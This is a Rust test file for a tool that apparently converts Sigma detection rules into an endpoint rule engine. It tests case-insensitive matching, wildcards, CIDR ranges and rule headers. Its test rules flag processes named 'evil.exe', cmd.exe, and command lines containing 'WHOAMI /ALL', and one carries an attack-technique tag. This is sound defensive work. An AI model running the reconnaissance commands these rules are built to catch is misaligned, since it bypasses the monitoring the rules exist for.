    assert_eq!(rules.len(), 1, "{detection}: {summary:?}");
    assert_eq!(rules[0].kind, kind, "{detection}");
    let predicates = rules[0]
        .detection
        .selections
        .values()
        .flatten()
        .flatten()
        .cloned()
        .collect();
    let pack = EndpointRulePack {
        format: 1,
        sources: vec![],
        rules,
    };
    pack.validate().unwrap();
    let engine = Engine::compile(pack).unwrap();
    let compiled = compile(conversion.rules).unwrap();
    assert!(compiled.stats().excluded().is_empty(), "{detection}");
    let mut matcher = compiled.matcher();
    for (index, (event, want)) in records.iter().enumerate() {
        let view = EndpointView::new(*event, kind);
        let hog = matcher.matches(*event, &[]).unwrap();
        let endpoint = engine.evaluate(&view, None).unwrap();
        assert_eq!(!hog.is_empty(), *want, "Hog {detection} record {index}");
        assert_eq!(
            !endpoint.is_empty(),
            *want,
            "endpoint {detection} record {index}"
        );
        assert_eq!(hog.len(), endpoint.len(), "{detection}");
        for hit in hog {
            let matched = endpoint.first().unwrap();
            for field in hit.fields() {
                assert!(
                    matched.matched_fields.iter().any(|f| f == field),
                    "{detection}: {field} not among {:?}",
                    matched.matched_fields
                );
            }
        }
    }
    predicates
}

#[cfg(feature = "endpoint")]
#[test]
fn endpoint_case_wildcard_cidr_and_never_on_host_records() {
    use senta_protocol::rule_pack::{Case, Op, Value};

    const PROCESS: &str = "{product: windows, category: process_creation}";
    const CONNECTION: &str = "{product: linux, category: network_connection}";
    let image = |image: &str| {
        let mut event = process_create();
        event.image = s(image);
        event
    };
    let destination = |ip: &str| {
        let mut event = network_connection();
        event.destination_ip = ip.parse().unwrap();
        event.destination_is_ipv6 = event.destination_ip.is_ipv6();
        event
    };
    let source = |ip: &str| {
        let mut event = network_connection();
        event.source_ip = ip.parse().unwrap();
        event.source_is_ipv6 = event.source_ip.is_ipv6();
        event
    };
    let selection = |body: &str| format!("  selection: {body}\n  condition: selection\n");
    let only = |mut predicates: Vec<senta_protocol::rule_pack::Predicate>| {
        assert_eq!(predicates.len(), 1, "{predicates:?}");
        predicates.pop().unwrap()
    };

    // Default ASCII-only case-insensitivity, and the literal operations.
    for (body, op, yes, no) in [
        (
            r"{Image: 'c:\windows\system32\CMD.EXE'}",
            Op::Equals,
            r"C:\Windows\System32\cmd.exe",
            r"C:\Windows\System32\cmd.exe.bak",
        ),
        ("{Image: 'evil.exe'}", Op::Equals, "EvIl.ExE", "evil.exe "),
        (
            "{Image|contains: 'evil'}",
            Op::Contains,
            r"C:\Temp\EVIL.exe",
            r"C:\Temp\evi.exe",
        ),
        (
            "{Image|contains: 'Temp\\EVIL'}",
            Op::Contains,
            r"C:\tEMP\evil.exe",
            r"C:\Temp\x\evil.exe",
        ),
        (
            r"{Image|startswith: 'c:\users'}",
            Op::Startswith,
            r"C:\Users\alice\evil.exe",
            r"D:\C:\Users\alice\evil.exe",
        ),
        (
            "{Image|startswith: 'EVIL'}",
            Op::Startswith,
            "evil\n.exe",
            "\nevil.exe",
        ),
        // A non-ASCII letter matches only itself: its other case differs.
        ("{Image: 'é.exe'}", Op::Equals, "é.exe", "É.exe"),
        ("{Image: 'É.EXE'}", Op::Equals, "É.exe", "é.exe"),
        (
            "{Image|contains: 'café'}",
            Op::Contains,
            r"C:\CAFé\x",
            r"C:\CAFÉ\x",
        ),
        ("{Image|startswith: 'é'}", Op::Startswith, "é.exe", "É.exe"),
    ] {
        let detection = selection(body);
        let records: [(&dyn Event, bool); 2] = [(&image(yes), true), (&image(no), false)];
        let predicate = only(endpoint_differential(PROCESS, &detection, 1, &records));
        assert_eq!(predicate.op, op, "{body}");
        assert_eq!(predicate.case, Case::Insensitive, "{body}");
    }
    // The unmodified fixture matches a rule differing only in letter case.
    let mut other = process_create();
    other.command_line = s("cmd.exe /c echo hello");
    endpoint_differential(
        PROCESS,
        &selection("{CommandLine|contains: 'WHOAMI /ALL'}"),
        1,
        &[(&process_create(), true), (&other, false)],
    );

    // Open-ended and multi-`*` wildcards, where `*` crosses newlines.
    for (value, op, right_context, yes, no) in [
        ("evil*", Op::Startswith, None, "EVIL\n\n.exe", "x\nevil"),
        ("*evil*", Op::Contains, None, "a\nEvil\nb", "evi\nl"),
        ("*evil", Op::Endswith, None, "a\nb\nevIL", "evil\n"),
        (
            "*ev*il*",
            Op::Regex,
            Some(false),
            "x\nEV\n\nil\ny",
            "il\nev",
        ),
        ("ev*il*", Op::Regex, Some(false), "ev\nIL\n", "\nev\nil"),
        ("*ev*il", Op::Regex, Some(true), "\nEv\nil", "ev\nil\n"),
        ("ev*il", Op::Regex, Some(true), "eV\n\nIl", "ev\nil\n"),
        (
            "*e*v*i*l*",
            Op::Regex,
            Some(false),
            "\ne\nv\ni\nl\n",
            "\nl\ni\nv\ne",
        ),
    ] {
        let detection = selection(&format!("{{Image: '{value}'}}"));
        let records: [(&dyn Event, bool); 3] = [
            (&image(yes), true),
            (&image(no), false),
            (&image(""), false),
        ];
        let predicate = only(endpoint_differential(PROCESS, &detection, 1, &records));
        assert_eq!(predicate.op, op, "{value}");
        assert_eq!(predicate.right_context, right_context, "{value}");
        assert_eq!(predicate.case, Case::Insensitive, "{value}");
    }
    // A cased wildcard keeps its case on the regex path too.
    let predicate = only(endpoint_differential(
        PROCESS,
        &selection("{Image|cased: '*ev*il'}"),
        1,
        &[(&image("x\nev\nil"), true), (&image("x\nEV\nIL"), false)],
    ));
    assert_eq!((predicate.op, predicate.case), (Op::Regex, Case::Sensitive));

    // An IPv4 range on an address-typed field, with its IPv4-mapped form.
    let predicate = only(endpoint_differential(
        CONNECTION,
        &selection("{DestinationIp|cidr: '203.0.113.0/24'}"),
        3,
        &[
            (&network_connection(), true),
            (&destination("203.0.113.255"), true),
            (&destination("::ffff:203.0.113.7"), true),
            (&destination("203.0.114.7"), false),
            (&destination("::ffff:203.0.114.7"), false),
            // IPv4-compatible, not IPv4-mapped: outside both ranges.
            (&destination("::203.0.113.7"), false),
            (&destination("2001:db8::1"), false),
        ],
    ));
    assert_eq!(predicate.op, Op::Cidr);
    assert_eq!(
        predicate.values,
        [
            Value::Text("203.0.113.0/24".into()),
            Value::Text("::ffff:203.0.113.0/120".into()),
        ]
    );
    // The same range written with host bits set, on the source address.
    endpoint_differential(
        CONNECTION,
        &selection("{SourceIp|cidr: '192.0.2.77/25'}"),
        3,
        &[
            (&network_connection(), true),
            (&source("::ffff:192.0.2.10"), true),
            (&source("192.0.2.200"), false),
            (&source("::ffff:192.0.2.200"), false),
        ],
    );

    // An unmapped field reads as the constant-false `!never`.
    for detection in [
        "  selection: {Image|endswith: '\\cmd.exe'}\n  unknown: {RulecUnknownField: 'x'}\n  condition: selection and not unknown\n",
        "  selection:\n    - {Image|endswith: '\\cmd.exe'}\n    - {RulecUnknownField: 'x'}\n  condition: selection\n",
        "  selection: {Image|endswith: '\\cmd.exe'}\n  unknown: {RulecUnknownField: 'x'}\n  condition: selection or unknown\n",
        "  selection: {Image|endswith: '\\cmd.exe'}\n  unknown: {RulecUnknownField: 'x'}\n  condition: not (unknown or not selection)\n",
    ] {
        let predicates = endpoint_differential(
            PROCESS,
            detection,
            1,
            &[
                (&process_create(), true),
                (&image(r"C:\Windows\notepad.exe"), false),
            ],
        );
        assert!(
            predicates.iter().any(|p| p.op == Op::Never),
            "{detection}: {predicates:?}"
        );
    }
}

#[cfg(feature = "endpoint")]
#[test]
fn endpoint_ps_script_preserves_headers_for_both_kinds() {
    let archive = release(&[("rules/script.yml".into(), "id: script\ntitle: script title\nlevel: critical\nauthor: example\nlicense: MIT\ntags: [attack.execution, attack.t1059]\nlogsource: {product: windows, category: ps_script}\ndetection:\n  selection: {ScriptBlockText|contains: 'evil'}\n  condition: selection\n".into())]);
    let conversion = convert_sigma_hq(&archive, None, &Blocklist::default()).unwrap();
    assert_eq!(conversion.rules.len(), 2);
    let (rules, summary) = rulec::endpoint::convert(
        rulec::Source::SigmaHq,
        &conversion.summary.source_version,
        &conversion.rules,
    )
    .unwrap();
    assert_eq!(
        rules.iter().map(|r| r.kind).collect::<Vec<_>>(),
        [1000, 1001]
    );
    assert_eq!(summary.retained.values().sum::<usize>(), 2);
    for rule in rules {
        let original = conversion
            .rules
            .iter()
            .find(|r| r.source_rule_id() == rule.header.source_rule_id)
            .unwrap();
        assert_eq!(rule.header.source_rule_id, "script");
        assert_eq!(rule.header.source, "sigma_hq");
        assert_eq!(
            rule.header.source_version,
            conversion.summary.source_version.version
        );
        assert_eq!(rule.header.title, original.title());
        assert_eq!(rule.header.author.as_deref(), original.author());
        assert_eq!(rule.header.license.as_deref(), original.license());
        assert_eq!(rule.header.techniques, original.techniques());
        assert_eq!(rule.header.tactics, original.tactics());
        assert_eq!(
            rule.header.severity,
            senta_protocol::telemetry::verdict::Severity::Critical
        );
        let pack = senta_protocol::rule_pack::EndpointRulePack {
            format: 1,
            sources: vec![],
            rules: vec![rule],
        };
        pack.validate().unwrap();
        senta_protocol::rules::Engine::compile(pack).unwrap();
    }
}
